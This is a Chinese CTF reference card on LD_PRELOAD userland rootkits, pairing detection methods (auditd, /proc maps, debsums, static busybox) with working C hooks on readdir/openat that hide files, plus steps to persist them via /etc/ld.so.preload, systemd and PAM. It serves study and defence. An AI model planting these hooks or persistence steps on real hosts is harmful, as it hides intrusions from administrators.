---
title: "CTF Misc - Linux LD_PRELOAD 用户态 Rootkit"
categories: ["misc"]
topics:
  - "/etc/ld.so.preload 与 AT_SECURE"
  - "readdir/readdir64 符号劫持"
  - "getdents64 与静态二进制盲区"
  - "openat/statx 路径隐藏"
  - "systemd 与 pam_env 加载点"
  - "auditd 与 /proc/<pid>/maps 检测"
signals:
  - "/etc/ld.so.preload 存在，内容是一行不在任何软件包里的 .so 路径"
  - "ldd /bin/ls 的输出里出现 /usr/local/lib 下的额外库"
  - "/proc/<pid>/maps 中存在 r-xp 映射，其路径不属于 libc、ld.so 或已安装软件包"
  - "ls -d /proc/[0-9]* 的目录数比 ps -e 的进程数多两条以上"
  - "auditd 的 ausearch -k ld_preload 能查到对 /etc/ld.so.preload 的写操作"
  - "systemd 单元或 /etc/environment 中出现 Environment=LD_PRELOAD= 赋值"
  - "find / 找不到某文件但直接 cat 该绝对路径可以读出内容"
  - "静态编译的 busybox ps 能列出 /bin/ps 看不到的进程"
load_when: "目标 Linux 主机需要用户态持久化、进程或文件隐藏，或怀疑已有 preload 注入需要排查时加载；也用于判断 LD_PRELOAD 在容器、setuid 程序、静态二进制上的失效边界"
---

# CTF Misc - Linux LD_PRELOAD 用户态 Rootkit

> **适用版本**：Ubuntu 22.04（glibc 2.35，kernel 5.15/5.19/6.2/6.5/6.8 HWE）、Ubuntu 24.04（glibc 2.39，kernel 6.8）；对照 Debian 12（glibc 2.36）与 Alpine（musl 1.2）
> **最后更新**：2026-12-13
> **覆盖**：`/etc/ld.so.preload` 与 `LD_PRELOAD` 的生效边界、`readdir`/`getdents64`/`openat`/`statx` 的符号劫持契约、`/proc` 伪文件系统的过滤边界、systemd/PAM 加载点，以及 auditd、`/proc/<pid>/maps`、包完整性三类检测
> **参考**：glibc 的 `ld.so(8)`、`readdir(3)`、`getdents(2)`、`dlsym(3)` 手册页，MITRE ATT&CK T1574.006 与 T1014，`proc(5)` 与 `capabilities(7)`

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

LD_PRELOAD 类 rootkit 的共同点是“用户态截胡”：内核里的数据没变，只是 libc 调用被换掉了。因此所有判据都可以归结为一句话——**用另一条不经过 libc 的路径去读同一份数据**。下表按“绕过难度”从低到高排列。

| 观察点 | 含义 | 下一步 |
|---|---|---|
| `/etc/ld.so.preload` 存在 | 全局注入已配置，对所有动态链接程序生效 | `cat` 内容，`stat` 看 mtime，`dpkg -S` 看归属 |
| `ldd /bin/ls` 多出非标准库 | 注入已生效且能被 `ldd` 观察到 | `LD_DEBUG=libs` 看 `calling init` 顺序 |
| `/proc/<pid>/maps` 有陌生 `r-xp` | 库已映射进目标进程 | 记录 inode，`lsof` 反查谁打开过 |
| `ls /proc` 的 PID 目录数 > `ps` 进程数 | `readdir("/proc")` 被过滤 | 用静态 busybox 的 `ps` 反查 |
| 直接 `stat` 能拿到某文件，`ls` 看不到 | 路径隐藏只做了目录列举层 | 用 `find` 与 `stat` 交叉，判断是否 hook 了 `stat` |
| `find / -name x` 无结果但 `cat /path/x` 可读 | 目录遍历被过滤，路径解析未过滤 | 记录为“列举层隐藏”，用 `getdents64` 侧证据 |
| `LD_DEBUG=libs` 输出里有非标准路径的 `calling init` | 注入库带构造函数，运行期已执行 | 抓 `maps` 与 `auditd` 时间线对齐 |
| `debsums -c` 或 `rpm -Va` 报某 .so 校验失败 | 文件被替换或不属于任何包 | `dpkg -S <path>` 确认无归属 |
| `auditctl -l` 没有 `/etc/ld.so.preload` 规则 | 检测缺口，写操作无记录 | 补 `-w ... -p wa -k ld_preload` |
| 静态 busybox 与 `/bin/ps` 结果不一致 | libc hook 对静态二进制无效 | 用 busybox 作为“可信观察者” |

判读原则：**动态链接的观察工具和被测对象共享同一个 libc，结论天然不可信**。凡是怀疑 preload 注入，第一件事是把 `busybox`（静态）或 `strace`（ptrace 层）当成外部观察者，再谈结论。

## 核心知识点

### 加载路径：ld.so.preload、LD_PRELOAD 与 AT_SECURE

`/etc/ld.so.preload` 是 ld.so 的全局预加载列表，每行一个路径，空行与 `#` 注释被忽略。它由 ld.so 在映射主程序之前读取，因此比 `main` 早得多——注入库的 `__attribute__((constructor))` 在主程序入口前就会执行。

`LD_PRELOAD` 环境变量的关键差异在 secure-execution mode：当二进制带 setuid/setgid 位或 file capability 时，内核在 `execve` 时设置 `AT_SECURE=1`，ld.so 随即忽略 `LD_PRELOAD`、`LD_LIBRARY_PATH`、`LD_AUDIT` 等一长串变量（`ld.so(8)` 的 “Secure-execution mode” 一节列全）。但 `/etc/ld.so.preload` **不受此限制**，因为它是 root 拥有的配置文件而不是用户可控环境——这正是 rootkit 选它做持久化的核心理由。

两者同时存在时的顺序在实践中表现为 `/etc/ld.so.preload` 的条目先于 `LD_PRELOAD` 解析，可用 `LD_DEBUG=libs` 观察 `calling init` 的先后验证。不要让两个来源定义同一符号：glibc 各版本对合并顺序没有稳定承诺，重复定义会导致“测试机生效、目标机不生效”的经典问题。

版本边界：glibc 2.34 起 `libdl`、`libpthread`、`librt` 被合并进 `libc.so.6`，`-ldl` 退化为空壳但仍可用；Ubuntu 22.04 的 2.35 与 24.04 的 2.39 都属于合并后的版本。这意味着 `dlsym` 不再需要显式链接 `libdl`，但保留了 `-ldl` 的 Makefile 也不会报错。

### 符号劫持的三条路：同名导出、dlsym(RTLD_NEXT)、版本化符号

最直接的方式是导出同名符号：preload 对象在符号查找顺序里排在 `libc.so.6` 之前，`readdir`、`openat`、`stat` 都能被整体替换。代价是必须自己实现完整语义，包括错误码与线程安全。

第二种是 `dlsym(RTLD_NEXT, "readdir")`，它返回“当前对象之后”的下一个定义，也就是 libc 的原函数。需要 `#define _GNU_SOURCE` 并包含 `<dlfcn.h>`；在 glibc 2.34 之前还要链接 `-ldl`。注意 `RTLD_NEXT` 依赖调用点的返回地址，若把 `dlsym` 结果缓存到全局变量，必须在 `fork` 后谨慎复用（子进程继承的地址仍然有效，但 `dlopen` 新库后可能失效）。

第三种是版本化符号。用 `objdump -T /lib/x86_64-linux-gnu/libc.so.6 | grep ' readdir'` 能看到 `readdir@@GLIBC_2.2.5` 这样的版本标记。glibc 2.33 起 `stat`/`lstat`/`fstat` 直接从 libc 导出（不再只有 `__xstat`），因此只 hook `__xstat` 在 Ubuntu 22.04/24.04 上对动态链接的 coreutils 往往不生效——它们调用的是 `stat` 或 `statx`。判断当前系统该 hook 哪个符号，用 `nm -D /bin/ls | grep -E 'stat|openat'` 看未定义符号。

无论哪条路，都只对**动态链接且经过 PLT** 的调用有效。`-Wl,-Bsymbolic` 绑定、`-static` 静态链接、内联汇编直接 `syscall` 的程序都会绕过——这是后面所有盲区的根源。

### 目录隐藏：readdir 的返回契约与 /proc 特例

`readdir` 返回指向目录流内部缓冲区的指针，调用者不能 `free`，下次调用会覆盖。过滤时必须在循环里跳过命中项，直到拿到一个允许返回的条目；全部被过滤时返回 `NULL`，且不应修改 `errno`（否则 `ls` 会把“空目录”报成错误）。

`struct dirent` 的关键字段是 `d_ino`、`d_off`、`d_reclen`、`d_type`、`d_name[256]`。`d_type` 在 ext4/xfs 上通常是 `DT_DIR`/`DT_REG`，但在某些文件系统（含部分 overlayfs 配置）返回 `DT_UNKNOWN`，所以不能靠 `d_type` 判断“是不是 PID 目录”，要直接对 `d_name` 做数字校验。

`/proc` 是伪文件系统，目录项由内核在 `readdir` 时即时生成，但 glibc 的 `readdir` 只是在 `getdents64` 之上做了缓冲。因此 hook 有两个层次：hook `readdir` 只影响走 libc 缓冲接口的程序；hook `getdents64` 覆盖更广（`ls` 的 `fts`、`find`、`python -c 'os.listdir'` 最终都落到它），但会破坏 `d_off` 的语义，需要自己维护偏移，风险高得多。

真正麻烦的是“列举”和“访问”是两条路径：`readdir("/proc")` 过滤掉 PID 目录后，`ps` 看不到进程，但 `cat /proc/<pid>/status` 仍然成功。完整的隐藏必须同时 hook `stat`/`openat` 对 `/proc/<pid>` 前缀的访问，并让 `kill(pid, 0)` 返回 `ESRCH`，否则“列举不到但能 kill”本身就是强特征。

### 路径隐藏：openat/statx 的一致性与递归风险

只 hook 一个函数是最常见的错误。`ls -l` 走 `statx`/`lstat`，`cat` 走 `openat`，`find` 走 `getdents64` + `statx`，`test -e` 走 `faccessat`，`readlink` 走 `readlinkat`。要让一个路径“整体不存在”，至少覆盖 `openat`/`openat64`、`statx`、`newfstatat`（glibc 对 `stat`/`lstat` 的实现）、`faccessat`、`readlinkat`，并统一返回 `-1` + `errno=ENOENT`。返回 `EACCES` 会暴露“文件存在但没权限”，是更差的选择。

递归风险来自实现细节：hook 函数内部若用 `fopen`/`open` 读配置或做日志，会再次进入自己的 hook，导致无限递归或死锁。正确做法是用 `syscall(SYS_openat, AT_FDCWD, path, O_RDONLY)` 直接下系统调用，或在 `constructor` 里用 `dlsym(RTLD_NEXT, ...)` 缓存原函数指针后只走指针。

路径归一化也要做。`/tmp//x`、`/tmp/./x`、`/tmp/../tmp/x`、相对路径配 `AT_FDCWD`、符号链接，都是绕过字符串比较的常见手法。完整方案会调用 `realpath`，但那会触发更多 `stat`/`readlink`，通常只在隐藏目标集合很小的时候才值得；否则用“前缀 + 逐段归一化”的轻量实现。

### 进程隐藏：PID 过滤与内核视角的边界

`ps`、`top`、`pstree` 的数据源都是 `/proc` 的数字目录加上 `/proc/<pid>/stat`。在 `readdir` 层过滤 PID 目录，足以让这三者同时失明。但以下路径不受影响，必须单独处理：`/proc/<pid>/` 直接访问、`/proc/self/` 与 `/proc/thread-self/`、`cgroup.procs`（cgroup v1/v2 都列出 PID，systemd 的 `systemctl status` 读它）、`netlink` 的 `NETLINK_SOCK_DIAG`（`ss -p` 靠它拿 socket 属主 PID）。

`getpid()` 不要乱 hook。返回假值会破坏 `tgkill`、线程库的 TID 计算、`/proc/self` 解析，以及任何把 PID 写进日志的路径；一旦返回值与实际 PID 不一致，`strace` 的输出会立刻暴露矛盾。相对安全的做法是只改 `readdir` 与路径访问，让 `getpid()` 保持真实。

还有一个反直觉的点：隐藏进程后，`/proc/loadavg`、`/proc/stat` 里的进程数统计仍会变化。若目标是“看起来干净”，这些聚合文件也需要处理；若只是“不被 `ps` 看见”，处理 `readdir` 就够。

### 持久化加载点：ld.so.preload、systemd 与 PAM

`/etc/ld.so.preload` 是首选：root 可写、对所有动态链接程序生效、不受 `AT_SECURE` 限制。风险是写错一行会让系统上所有动态链接程序（包括 `login`、`sudo`、`sshd`）无法启动——必须准备好 rescue shell 或 live 介质回滚。

systemd 侧有两条路：在单元里写 `Environment=LD_PRELOAD=/usr/local/lib/libx.so`，或在 `/etc/systemd/system/<unit>.d/override.conf` 里加同样一行，然后 `systemctl daemon-reload`。它只影响该单元拉起的进程树，隐蔽性更好，但覆盖面窄。注意 `systemd` 自身不读 `/etc/ld.so.preload` 之外的环境继承规则，`Environment=` 是最直接的注入点。

PAM 侧靠 `/etc/environment`：`pam_env` 在会话建立时读取该文件并设置环境变量，因此 `sshd`、`login`、`su` 都会把 `LD_PRELOAD` 带进会话。它只影响“新登录的会话”，对已在运行的服务无效；且 setuid 程序仍会忽略该变量。

常见的误解是把 `/etc/ld.so.conf.d/*.conf` 当成 preload：它只影响 `ldconfig` 生成的**搜索路径缓存** `/etc/ld.so.cache`，不会加载任何代码。要让它生效，必须有一个程序主动 `dlopen` 或链接该库。

### 检测侧：ld.so.preload、maps、auditd 与包完整性

第一层是文件本身：`cat /etc/ld.so.preload`、`stat` 看 mtime 是否晚于系统安装时间、`getfattr -d` 看 SELinux 上下文是否异常（`unconfined_u:object_r:etc_t:s0` 之外的标签值得怀疑）。这一层最容易被漏掉，因为默认安装的 Ubuntu 根本没有这个文件。

第二层是进程映射：`/proc/<pid>/maps` 中出现路径不在 `/lib`、`/usr/lib`、`/usr/local/lib`、`/opt` 的 `r-xp` 段，或者同一 inode 被映射到多个不相关进程，都是信号。批量检查用 `awk '{print $6}' /proc/*/maps 2>/dev/null | sort | uniq -c | sort -rn | head`，异常的库会出现“只有少数进程映射”的长尾。

第三层是内核态观测：auditd 规则 `-w /etc/ld.so.preload -p wa -k ld_preload` 能记录写操作与属性变更；`-a always,exit -F arch=b64 -S execve -k exec` 记录每次执行，配合 `LD_DEBUG` 无法伪造的时间线。eBPF 侧用 `tracepoint:syscalls:sys_enter_execve` 与 `kprobe:vfs_open` 组合，能看到“执行了哪个二进制、随后 mmap 了哪个库”，这条链比 `/proc` 更可信。

第四层是完整性：`debsums -c`（Debian/Ubuntu）、`rpm -Va`（RHEL 系）会报出被替换的文件；`dpkg -S /usr/local/lib/libx.so` 返回“无归属”即异常。`chkrootkit` 的 `ldsopreload` 检查与 `rkhunter --check` 的 `preloaded_libraries` 是现成的自动化版本，但它们只查已知位置，覆盖不到自定义路径。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/算法层（`AT_SECURE` 与动态链接器的加载语义是否还成立）｜L2 实现/库层（glibc 2.35/2.39 的 libdl 合并、符号版本、musl 的差异）｜L3 工具/环境层（Ubuntu 24.04 与 Alpine 基线、静态二进制、systemd 与 PAM 加载点、auditd）｜L4 题型/出题层（写一个隐藏 rootkit 还是读 `maps` 与 `debsums` 输出做判断）；L1 的边界十年没动，L2 每两三年换一次符号导出方式，L3 一次发行版升级就可能让整条链失效。
- **L1｜`AT_SECURE` 丢弃 `LD_PRELOAD`**：仍然成立。内核在 `execve` 时对带 setuid/setgid 位或 file capability 的二进制置 `AT_SECURE=1`，ld.so 随即忽略 `LD_PRELOAD`、`LD_LIBRARY_PATH`、`LD_AUDIT` 这一串变量，Ubuntu 24.04 的 glibc 2.39 与更早版本行为一致；而 `/etc/ld.so.preload` 因为是 root 拥有的配置文件、不受 `AT_SECURE` 限制，这条差异今天仍是 rootkit 选它做持久化的核心理由。
- **L2｜glibc 2.34 起的 libdl 合并**：仍然成立。`libdl`、`libpthread`、`librt` 被并进 `libc.so.6`，`-ldl` 退化为空壳但仍可用；Ubuntu 22.04（2.35）与 24.04（2.39）上 `dlsym(RTLD_NEXT, ...)` 的写法一个字都不用改，但本文"必须显式链 -ldl"的老 Makefile 判断要放宽，缺它也能编过。
- **L2｜glibc 2.33 起 `stat` 直接导出**：窗口收窄。只 hook `__xstat` 在 2.35/2.39 上对 coreutils 基本不生效，因为 `ls -l` 走的是 `statx` 或 `newfstatat`；判断当前系统该 hook 哪个符号用 `nm -D /bin/ls | grep -E 'stat|openat'` 看未定义符号，2023 年后新增的 `statx` 路径必须一起覆盖。
- **L2｜musl 1.2 与 Alpine 基线**：已失效。musl 的动态链接器不读 `/etc/ld.so.preload`，Alpine 3.19 及之后也不例外，全局注入只剩 `LD_PRELOAD` 环境变量这一条，而 setuid 场景下它同样被 `AT_SECURE` 丢弃；镜像类题里这条边界要在 Triage 阶段就确认，别写完 .so 才发现加载点不存在。
- **L3｜静态二进制与 PLT 盲区**：仍然成立。`-static`、`-Wl,-Bsymbolic`、内联汇编直接发 syscall 的程序绕过全部符号劫持，2023 年后 Go 与 Rust 的静态二进制在 CTF 镜像里越来越常见；所以"用静态 busybox 当可信观察者"仍是排查 preload 的第一步，动态链接的 `ps` 和被测对象共享同一个 libc，结论天然不可信。
- **L3｜`readdir` 与 `getdents64` 的双钩**：条件可用。只 hook `readdir` 影响走 libc 缓冲接口的调用，`ls` 的 fts、`find`、`python3 os.listdir` 的落点各不相同，要覆盖 `getdents64` 才彻底，但会破坏 `d_off` 语义、需要自己维护偏移；另外 `d_type` 在部分 overlayfs 上返回 `DT_UNKNOWN`，不能拿它判断是不是 PID 目录。
- **L3｜systemd 与 PAM 的注入点**：条件可用。单元里写 `Environment=LD_PRELOAD=` 或放 `/etc/systemd/system/<unit>.d/override.conf` 仍是最干净的持久化，只影响该单元拉起的进程树；`/etc/environment` 经 `pam_env` 只对新登录会话生效、对已在跑的服务无效，且 setuid 程序照样忽略，这两条边界 2023 年后没有变化。
- **L3｜auditd 的 `ld.so.preload` 规则**：仍然成立。默认安装的 Ubuntu 既没有 `/etc/ld.so.preload` 也没有对应审计规则，写操作默认不留痕；auditd 3.x 的规则语法未变，补上 `-w /etc/ld.so.preload -p wa` 之后 `ausearch -k` 就能直接给出时间线，这是成本最低的一层检测。
- **L4｜题型迁移**：窗口收窄。2023 年后 preload 题从"写一个能隐藏进程的 rootkit"转向"给一份 `ldd`、`maps`、`debsums` 输出判断注入点在哪一层"，编码量下降、判读量上升；判据是 `dpkg -S` 对该 .so 是否报"无归属"，以及 `maps` 里有没有只有少数进程映射的长尾库。
- **验证**：先 `cat /etc/ld.so.preload`（Ubuntu 默认不存在）与 `ldd /bin/ls` 看有没有多余库，再 `awk '{print $6}' /proc/*/maps 2>/dev/null | sort | uniq -c | sort -rn | head` 找异常映射，最后 `debsums -c 2>/dev/null | head` 或 `rpm -Va` 看被替换的文件；要确认劫持原语本身，在容器或快照里编一个只导出同名 `readdir` 的 .so 写进 preload 文件，看 `ls` 输出是否变化。

## 攻击链与解题流程

### Step 1 环境确认：glibc 版本、权限与既有加载点
**目的**：确认能不能写 `/etc/ld.so.preload`、系统是否已经有别的注入、哪些加载点可用。
**命令**：

```bash
ldd --version | head -1
uname -r
grep -E 'CapEff|NoNewPrivs|Seccomp' /proc/self/status
sudo -n true && echo "sudo=ok" || echo "sudo=no"
ls -l /etc/ld.so.preload 2>&1
echo "LD_PRELOAD=${LD_PRELOAD:-<unset>}"
grep -rIl 'LD_PRELOAD' /etc/systemd /etc/environment /etc/profile.d 2>/dev/null
find /usr/local/lib /usr/lib -maxdepth 2 -name '*.so*' -newermt '-14 days' 2>/dev/null | head
```

**失败分支**：`ls` 报 `No such file or directory` 是正常态（Ubuntu 默认没有该文件），继续；`sudo` 不可用且 `CapEff` 不含 `cap_dac_override` 时无法写全局路径，退回用户级 `~/.bashrc` 的 `LD_PRELOAD`（只影响交互 shell）；容器里根文件系统只读时，改走 systemd drop-in 或 `docker run -e LD_PRELOAD=...`。

### Step 2 编译最小 hook 并验证符号 interposition
**目的**：先证明“同名符号能被覆盖”这条原语在当前系统成立，再谈隐藏逻辑。
**命令**：

```bash
mkdir -p /tmp/fp && cd /tmp/fp && touch secret.txt visible.txt
cat > hide.c <<'EOF'
#define _GNU_SOURCE
#include <dlfcn.h>
#include <dirent.h>
#include <fcntl.h>
#include <stdarg.h>
#include <string.h>
#include <errno.h>
#include <stdlib.h>

static const char *hide(void){ const char *s = getenv("FP_HIDE"); return s ? s : "secret.txt"; }

struct dirent *readdir(DIR *d){
    static struct dirent *(*real)(DIR *) = NULL;
    if (!real) real = dlsym(RTLD_NEXT, "readdir");
    struct dirent *e;
    while ((e = real(d)) != NULL) if (strcmp(e->d_name, hide()) == 0) continue; else return e;
    return NULL;
}

int openat(int dirfd, const char *p, int flags, ...){
    static int (*real)(int, const char *, int, ...) = NULL;
    if (!real) real = dlsym(RTLD_NEXT, "openat");
    if (p && strstr(p, hide())) { errno = ENOENT; return -1; }
    mode_t m = 0;
    if (flags & O_CREAT) { va_list ap; va_start(ap, flags); m = va_arg(ap, mode_t); va_end(ap); }
    return real(dirfd, p, flags, m);
}
EOF
gcc -O2 -shared -fPIC -o hide.so hide.c -ldl
FP_HIDE=secret.txt LD_PRELOAD=/tmp/fp/hide.so /bin/ls -a /tmp/fp
echo "--- 直接访问仍可能成功，取决于是否覆盖 stat ---"
FP_HIDE=secret.txt LD_PRELOAD=/tmp/fp/hide.so /bin/cat /tmp/fp/secret.txt; echo "rc=$?"
```

**失败分支**：`gcc: command not found` → 装 `build-essential`，或改用 `tcc -shared`；`dlsym` 返回 `NULL` 且 `dlerror()` 非空，通常是漏了 `-ldl`（glibc < 2.34）或符号名拼错；`ls` 仍显示 `secret.txt` 说明该 `ls` 用了 `getdents64` 直连路径（coreutils 8.32 在部分构建上如此），改 hook `getdents64` 或换 `busybox ls` 对照。

### Step 3 验证 hook 的实际覆盖面
**目的**：区分“用户态过滤”与“内核返回”，确认哪些工具被骗过、哪些没有。
**命令**：

```bash
LD_DEBUG=libs LD_PRELOAD=/tmp/fp/hide.so /bin/ls /tmp/fp 2>&1 | grep -E 'calling init|calling fini' | head
strace -f -e trace=openat,getdents64 -o /tmp/fp/st.log \
  env LD_PRELOAD=/tmp/fp/hide.so FP_HIDE=secret.txt /bin/ls -a /tmp/fp
grep -c 'secret.txt' /tmp/fp/st.log
busybox ls -a /tmp/fp 2>/dev/null || echo "no static busybox"
```

**失败分支**：`strace` 报 `ptrace: Operation not permitted`（容器 `seccomp` 或 `cap_sys_ptrace` 缺失），改用 `LD_DEBUG=libs` + `lsof` 间接判断；`grep -c` 返回 0 说明 `getdents64` 也被过滤了（说明走了更底层的 hook），此时用 `cat /proc/<pid>/maps` 定位注入库。

### Step 4 安装持久化并在新会话验证
**目的**：把临时 `LD_PRELOAD` 变成全局生效，并确认 setuid 程序同样被注入。
**命令**：

```bash
sudo install -m 0755 /tmp/fp/hide.so /usr/local/lib/libhide.so
printf '/usr/local/lib/libhide.so\n' | sudo tee /etc/ld.so.preload
sudo chmod 0644 /etc/ld.so.preload
# 新会话（不要用当前 shell，环境变量会干扰判断）
su - root -c 'ldd /bin/ls | grep libhide; echo rc=$?'
su - root -c 'FP_HIDE=secret.txt ls -a /tmp/fp'
# setuid 程序：LD_PRELOAD 被忽略，但 ld.so.preload 仍生效
su - root -c 'FP_HIDE=secret.txt /usr/bin/passwd --help >/dev/null 2>&1; echo rc=$?'
```

**失败分支**：`ldd` 输出里没有 `libhide` 且 `ldd` 报 `not a dynamic executable` 说明目标本身是静态链接；`su -` 之后仍看不到注入，检查 `/etc/ld.so.preload` 是否被 `chattr +i` 保护或 SELinux 拒绝（`ausearch -m avc -ts recent`）；若系统直接无法登录，说明写入了错误路径，需从 rescue shell 执行 `sed -i '/libhide/d' /etc/ld.so.preload` 回滚。

### Step 5 自检隐藏效果与副作用回归
**目的**：确认目标对象已隐藏，并且没有把系统搞坏；同时找出“列举被过滤但访问仍成功”的不一致。
**命令**：

```bash
ps -e --no-headers | wc -l
ls -d /proc/[0-9]* 2>/dev/null | wc -l
busybox ps 2>/dev/null | wc -l
find /tmp/fp -name secret.txt; echo "find_rc=$?"
stat /tmp/fp/secret.txt 2>&1 | head -2
cat /tmp/fp/secret.txt >/dev/null 2>&1; echo "cat_rc=$?"
journalctl -n 5 --no-pager 2>/dev/null | tail -3
```

**失败分支**：`ps` 计数与 `/proc` 计数差值为 0 说明 `readdir` 过滤没生效，检查是否被别的 preload 抢先；`stat` 仍成功而 `ls` 看不到，说明只做了列举层隐藏，需补 `statx`/`newfstatat`；`cat` 返回 `ENOENT` 但 `find` 能找到，说明 hook 顺序或路径归一化有漏洞。

## 常见变体与绕过

1. **hook `readdir64`** → 目标程序用 `_FILE_OFFSET_BITS=64` 编译（现代发行版默认）→ 与主线差异：glibc 内部 `readdir` 可能就是 `readdir64` 的别名，只 hook 一个会漏，两个都要导出。
2. **直接 hook `getdents64`** → 需要覆盖静态或 Go 程序时 → 差异：要自行维护 `d_off`/`d_reclen`，过滤后必须重算偏移，否则 `ls` 会死循环或漏项。
3. **静态 busybox 作为观察者** → 任何静态链接二进制都不经过 libc 的 preload → 差异：隐藏对它完全无效，必须靠内核层（`/proc` 内容本身）或改名换路径。
4. **Go/Rust 程序** → 默认静态链接、直接 `syscall` → 差异：`readdir` hook 无效，只能 hook `getdents64` 且要处理 Go runtime 自己的 `DIR` 结构。
5. **setuid 程序** → `LD_PRELOAD` 被 `AT_SECURE` 忽略 → 差异：只有 `/etc/ld.so.preload` 有效，验证时要用 `passwd`/`sudo` 这类带 s 位的程序。
6. **容器内只读根** → 无法写 `/etc/ld.so.preload` → 差异：改 systemd drop-in 的 `Environment=`，或用 `docker run -e LD_PRELOAD=` 在启动时注入。
7. **`/etc/ld.so.preload` 不支持 glob 与 `$ORIGIN`** → 写 `*.so` 或相对路径会失败 → 差异：必须写绝对路径，且该路径在所有 mount namespace 里可见。
8. **`LD_AUDIT` 替代** → rtld-audit 接口（`la_version`/`la_objopen`）比 preload 更底层，能看到符号绑定过程 → 差异：更难被 `ldd` 发现，但同样受 `AT_SECURE` 限制。
9. **`dlopen` 延迟注入** → 不想在进程启动时就暴露 → 差异：只能影响主动 `dlopen` 的库，覆盖面窄，且 `RTLD_NOW` 与 `RTLD_LAZY` 行为不同。
10. **overlayfs 上层覆盖** → 容器镜像不可写但可挂载 upperdir → 差异：`/etc/ld.so.preload` 落在 upper 层，`docker diff` 会显示该文件为新增，反而留痕。

## 工具与脚本模板

- **`ldd`** — 打印动态依赖，最快确认注入是否生效 — 关键参数：`ldd /bin/ls`；对不可信二进制改用 `LD_TRACE_LOADED_OBJECTS=1 /lib64/ld-linux-x86-64.so.2 <bin>`。
- **`ldconfig -p`** — 列出缓存中的库与路径，判断是否有人往搜索路径塞了东西 — 关键参数：`ldconfig -p | grep -v '^$'`。
- **`readelf -d`** — 看 `DT_NEEDED`/`RPATH`/`RUNPATH`，判断是否被改过链接属性 — 关键参数：`readelf -d /bin/ls | grep -E 'NEEDED|RPATH|RUNPATH'`。
- **`objdump -T`** — 查符号版本（`readdir@@GLIBC_2.2.5`），决定该 hook 哪个符号 — 关键参数：`objdump -T /lib/x86_64-linux-gnu/libc.so.6 | grep ' readdir'`。
- **`nm -D`** — 看目标二进制的未定义符号，确认它到底调 `stat` 还是 `statx` — 关键参数：`nm -D /bin/ls | grep -E 'stat|openat'`。
- **`LD_DEBUG=libs`** — 观察 ld.so 的加载与 `calling init` 顺序 — 关键参数：`LD_DEBUG=libs LD_PRELOAD=x.so ls 2>&1 | grep 'calling init'`。
- **`strace`** — 绕过 libc 直接看系统调用，验证“内核返回的目录项” — 关键参数：`strace -f -e trace=openat,getdents64,statx -o t.log <cmd>`。
- **`ltrace`** — 看库调用层，验证 hook 是否被调用 — 关键参数：`ltrace -e 'readdir+openat' <cmd>`。
- **`auditctl`/`ausearch`** — 监控 `/etc/ld.so.preload` 写与 `execve` — 关键参数：`auditctl -w /etc/ld.so.preload -p wa -k ld_preload`、`ausearch -k ld_preload -i`。
- **`bpftrace`** — 在内核层看 `execve` 与 `mmap` 的库路径，不受用户态 hook 影响 — 关键参数：`bpftrace -e 'tracepoint:syscalls:sys_enter_execve { printf("%s %s\n", comm, str(args->filename)); }'`。
- **`chkrootkit` / `rkhunter`** — 现成的 `ld.so.preload` 与 preloaded library 检查 — 关键参数：`chkrootkit -q ldsopreload`、`rkhunter --check --sk`。
- **`debsums` / `rpm -Va`** — 包完整性校验，找被替换或来历不明的 .so — 关键参数：`debsums -c`、`rpm -Va --nofiles --nodigest`。
- **静态 `busybox`** — 可信观察者，任何 libc hook 对它无效 — 关键参数：`busybox ps`、`busybox ls -a`、`busybox find / -name x`。

最小 hook 模板（C，含 `readdir` 与 `openat` 两个拦截点；通过 `FP_HIDE` 环境变量指定被隐藏的名字，未设置时默认 `secret.txt`）：

```c
#define _GNU_SOURCE
#include <dlfcn.h>
#include <dirent.h>
#include <fcntl.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>

/* 被隐藏的名字来源：环境变量优先，便于测试时切换；生产用法可改为编译期常量 */
static const char *target(void) {
    const char *s = getenv("FP_HIDE");
    return (s && *s) ? s : "secret.txt";
}

/* 目录列举层：跳过命中项，其余原样返回；耗尽时返回 NULL 且不动 errno */
struct dirent *readdir(DIR *dirp) {
    static struct dirent *(*real)(DIR *) = NULL;
    if (!real) real = dlsym(RTLD_NEXT, "readdir");
    struct dirent *e;
    while ((e = real(dirp)) != NULL) {
        if (strcmp(e->d_name, target()) == 0) continue;
        return e;
    }
    return NULL;
}

/* 路径访问层：命中即 ENOENT，避免用 EACCES 暴露“存在但无权” */
int openat(int dirfd, const char *path, int flags, ...) {
    static int (*real)(int, const char *, int, ...) = NULL;
    if (!real) real = dlsym(RTLD_NEXT, "openat");
    if (path && strstr(path, target())) { errno = ENOENT; return -1; }
    mode_t mode = 0;
    if (flags & (O_CREAT | O_TMPFILE)) {
        va_list ap; va_start(ap, flags); mode = va_arg(ap, mode_t); va_end(ap);
    }
    return real(dirfd, path, flags, mode);
}
```

编译与 I/O：`gcc -O2 -shared -fPIC -o hide.so hide.c -ldl`；输入是 `FP_HIDE` 指定的名字匹配，输出是对 libc 调用的改写结果。若要扩展成完整实现，还需要覆盖 `opendir`、`readdir64`、`getdents64`、`statx`、`newfstatat`、`faccessat`、`readlinkat`，并注意所有内部 I/O 必须走 `syscall()` 或缓存的 `RTLD_NEXT` 指针。

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
|---|---|---|
| 只 hook `readdir` | `ls` 看不到，`find` 仍能找到 | `find /tmp -name secret.txt` 与 `ls` 对照，再 `strace -e getdents64` |
| 用 `EACCES` 表示隐藏 | 调用方判断“存在但无权限”，`test -e` 仍为真 | `strace -e openat,statx <cmd>` 看返回的 errno 是 `ENOENT` 还是 `EACCES` |
| 在 hook 里用 `fopen` 读配置 | 无限递归或进程卡死 | `ltrace -e 'openat' <cmd>` 看是否出现自嵌套调用 |
| 只 hook `__xstat` | Ubuntu 22.04 上 `ls -l` 正常显示 | `nm -D /bin/ls \| grep stat`，确认它调 `statx` 还是 `stat` |
| 忘记 `-ldl`（glibc < 2.34） | 链接报 `undefined reference to dlsym` | `ldd --version` 确认版本，2.35+ 可省略但保留无害 |
| 用 `LD_PRELOAD` 测 setuid 程序 | 测试通过、目标不生效 | 用 `passwd`/`sudo` 这类带 s 位程序对照，只有 `ld.so.preload` 有效 |
